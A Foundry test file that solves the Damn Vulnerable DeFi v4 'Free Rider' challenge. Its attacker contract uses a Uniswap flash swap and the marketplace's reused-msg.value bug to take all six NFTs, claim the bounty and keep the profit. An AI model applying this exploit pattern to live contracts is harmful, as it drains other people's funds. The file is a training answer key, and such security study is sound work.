// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {WETH} from "solmate/tokens/WETH.sol";
import {IUniswapV2Pair} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Pair.sol";
import {IUniswapV2Factory} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Factory.sol";
import {IUniswapV2Router02} from "@uniswap/v2-periphery/contracts/interfaces/IUniswapV2Router02.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {FreeRiderNFTMarketplace} from "../../src/free-rider/FreeRiderNFTMarketplace.sol";
import {FreeRiderRecoveryManager} from "../../src/free-rider/FreeRiderRecoveryManager.sol";
import {DamnValuableNFT} from "../../src/DamnValuableNFT.sol";
import {IUniswapV2Callee} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Callee.sol";
import {IERC721Receiver} from "@openzeppelin/contracts/token/ERC721/IERC721Receiver.sol";

/// @dev Attacker contract that uses a Uniswap V2 flash swap + marketplace bug
///      to buy all NFTs for effectively free, send them to the recovery manager,
///      collect the bounty, and repay the flash loan.
contract FreeRiderAttacker is IUniswapV2Callee, IERC721Receiver {
    IUniswapV2Pair public immutable pair;
    WETH public immutable weth;
    FreeRiderNFTMarketplace public immutable marketplace;
    FreeRiderRecoveryManager public immutable recoveryManager;
    DamnValuableNFT public immutable nft;
    address public immutable player;

    uint256 private constant BORROW_AMOUNT = 15 ether; // just enough to satisfy marketplace price checks
    uint256 private constant NUM_NFTS = 6;

    constructor(
        IUniswapV2Pair _pair,
        WETH _weth,
        FreeRiderNFTMarketplace _marketplace,
        FreeRiderRecoveryManager _recoveryManager,
        DamnValuableNFT _nft,
        address _player
    ) {
        pair = _pair;
        weth = _weth;
        marketplace = _marketplace;
        recoveryManager = _recoveryManager;
        nft = _nft;
        player = _player;
    }

    /// @notice Entry point called by the player (tx.origin == player)
    function attack() external {
        // token0 is WETH (asserted in test), so we borrow WETH as amount0Out
        pair.swap(BORROW_AMOUNT, 0, address(this), abi.encode(BORROW_AMOUNT));
        // uniswapV2Call will be invoked as part of this call
    }

    /// @notice Uniswap V2 flash swap callback
    function uniswapV2Call(address sender, uint256 amount0, uint256 amount1, bytes calldata)
        external
        override
    {
        require(msg.sender == address(pair), "Not pair");
        require(sender == address(this), "Not attacker");

        uint256 amountWeth = amount0 > 0 ? amount0 : amount1;

        // 1) Turn borrowed WETH into ETH
        weth.withdraw(amountWeth); // contract now has 15 ETH

        // 2) Buy all 6 NFTs from the marketplace with a single call
        //    Marketplace bug: buyMany uses the same msg.value for every NFT and
        //    pays the *current owner* (which becomes us) as seller.
        uint256[] memory ids = new uint256[](NUM_NFTS);
        for (uint256 i = 0; i < NUM_NFTS; i++) {
            ids[i] = i;
        }
        marketplace.buyMany{value: amountWeth}(ids);
        // After this, we own all NFTs and end up with the same 15 ETH back in this contract.

        // 3) Send NFTs to the recovery manager. The recovery manager will check:
        //    - msg.sender == nft
        //    - tx.origin == beneficiary (player)  <-- satisfied, since player started the tx
        //    Once it has all 6 NFTs, it pays the bounty (45 ETH) to the address encoded in _data.
        for (uint256 i = 0; i < NUM_NFTS; i++) {
            nft.safeTransferFrom(address(this), address(recoveryManager), ids[i], abi.encode(address(this)));
        }
        // At this point, the bounty (45 ETH) has been paid to this contract.

        // 4) Repay the flash swap
        // We borrowed `amountWeth` and must repay at least amountWeth * 1000/997 + 1 to satisfy Uniswap's invariant.
        uint256 amountToRepay = (amountWeth * 1000) / 997 + 1;

        // Wrap enough ETH into WETH to repay the pair
        weth.deposit{value: amountToRepay}();
        weth.transfer(address(pair), amountToRepay);

        // 5) Send remaining ETH profit back to the player
        uint256 profit = address(this).balance;
        if (profit > 0) {
            payable(player).transfer(profit);
        }
    }

    /// @notice Required for receiving ERC721 safely
    function onERC721Received(address, address, uint256, bytes calldata)
        external
        pure
        override
        returns (bytes4)
    {
        return IERC721Receiver.onERC721Received.selector;
    }

    receive() external payable {}
}

contract FreeRiderChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recoveryManagerOwner = makeAddr("recoveryManagerOwner");

    // The NFT marketplace has 6 tokens, at 15 ETH each
    uint256 constant NFT_PRICE = 15 ether;
    uint256 constant AMOUNT_OF_NFTS = 6;
    uint256 constant MARKETPLACE_INITIAL_ETH_BALANCE = 90 ether;

    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 0.1 ether;
    uint256 constant BOUNTY = 45 ether;

    // Initial reserves for the Uniswap V2 pool
    uint256 constant UNISWAP_INITIAL_TOKEN_RESERVE = 15000e18;
    uint256 constant UNISWAP_INITIAL_WETH_RESERVE = 9000e18;

    WETH weth;
    DamnValuableToken token;
    IUniswapV2Factory uniswapV2Factory;
    IUniswapV2Router02 uniswapV2Router;
    IUniswapV2Pair uniswapPair;
    FreeRiderNFTMarketplace marketplace;
    DamnValuableNFT nft;
    FreeRiderRecoveryManager recoveryManager;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        // Player starts with limited ETH balance
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        // Deploy tokens to be traded
        token = new DamnValuableToken();
        weth = new WETH();

        // Deploy Uniswap V2 Factory and Router
        uniswapV2Factory = IUniswapV2Factory(deployCode("builds/uniswap/UniswapV2Factory.json", abi.encode(address(0))));
        uniswapV2Router = IUniswapV2Router02(
            deployCode("builds/uniswap/UniswapV2Router02.json", abi.encode(address(uniswapV2Factory), address(weth)))
        );

        token.approve(address(uniswapV2Router), UNISWAP_INITIAL_TOKEN_RESERVE);
        uniswapV2Router.addLiquidityETH{value: UNISWAP_INITIAL_WETH_RESERVE}(
            address(token), // token to be traded against WETH
            UNISWAP_INITIAL_TOKEN_RESERVE, // amountTokenDesired
            0, // amountTokenMin
            0, // amountETHMin
            deployer, // to
            block.timestamp * 2 // deadline
        );

        // Get a reference to the created Uniswap pair
        uniswapPair = IUniswapV2Pair(uniswapV2Factory.getPair(address(token), address(weth)));

        // Deploy the marketplace and get the associated ERC721 token
        // The marketplace will automatically mint AMOUNT_OF_NFTS to the deployer (see `FreeRiderNFTMarketplace::constructor`)
        marketplace = new FreeRiderNFTMarketplace{value: MARKETPLACE_INITIAL_ETH_BALANCE}(AMOUNT_OF_NFTS);

        // Get a reference to the deployed NFT contract. Then approve the marketplace to trade them.
        nft = marketplace.token();
        nft.setApprovalForAll(address(marketplace), true);

        // Open offers in the marketplace
        uint256[] memory ids = new uint256[](AMOUNT_OF_NFTS);
        uint256[] memory prices = new uint256[](AMOUNT_OF_NFTS);
        for (uint256 i = 0; i < AMOUNT_OF_NFTS; i++) {
            ids[i] = i;
            prices[i] = NFT_PRICE;
        }
        marketplace.offerMany(ids, prices);

        // Deploy recovery manager contract, adding the player as the beneficiary
        recoveryManager =
            new FreeRiderRecoveryManager{value: BOUNTY}(player, address(nft), recoveryManagerOwner, BOUNTY);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(uniswapPair.token0(), address(weth));
        assertEq(uniswapPair.token1(), address(token));
        assertGt(uniswapPair.balanceOf(deployer), 0);
        assertEq(nft.owner(), address(0));
        assertEq(nft.rolesOf(address(marketplace)), nft.MINTER_ROLE());
        // Ensure deployer owns all minted NFTs.
        for (uint256 id = 0; id < AMOUNT_OF_NFTS; id++) {
            assertEq(nft.ownerOf(id), deployer);
        }
        assertEq(marketplace.offersCount(), 6);
        assertTrue(nft.isApprovedForAll(address(recoveryManager), recoveryManagerOwner));
        assertEq(address(recoveryManager).balance, BOUNTY);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_freeRider() public checkSolvedByPlayer {
        // Deploy attacker contract as player
        FreeRiderAttacker attacker = new FreeRiderAttacker(
            uniswapPair,
            weth,
            marketplace,
            recoveryManager,
            nft,
            player
        );

        // Execute the flash swap + marketplace exploit
        attacker.attack();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private {
        // The recovery owner extracts all NFTs from its associated contract
        for (uint256 tokenId = 0; tokenId < AMOUNT_OF_NFTS; tokenId++) {
            vm.prank(recoveryManagerOwner);
            nft.transferFrom(address(recoveryManager), recoveryManagerOwner, tokenId);
            assertEq(nft.ownerOf(tokenId), recoveryManagerOwner);
        }

        // Exchange must have lost NFTs and ETH
        assertEq(marketplace.offersCount(), 0);
        assertLt(address(marketplace).balance, MARKETPLACE_INITIAL_ETH_BALANCE);

        // Player must have earned all ETH
        assertGt(player.balance, BOUNTY);
        assertEq(address(recoveryManager).balance, 0);
    }
}
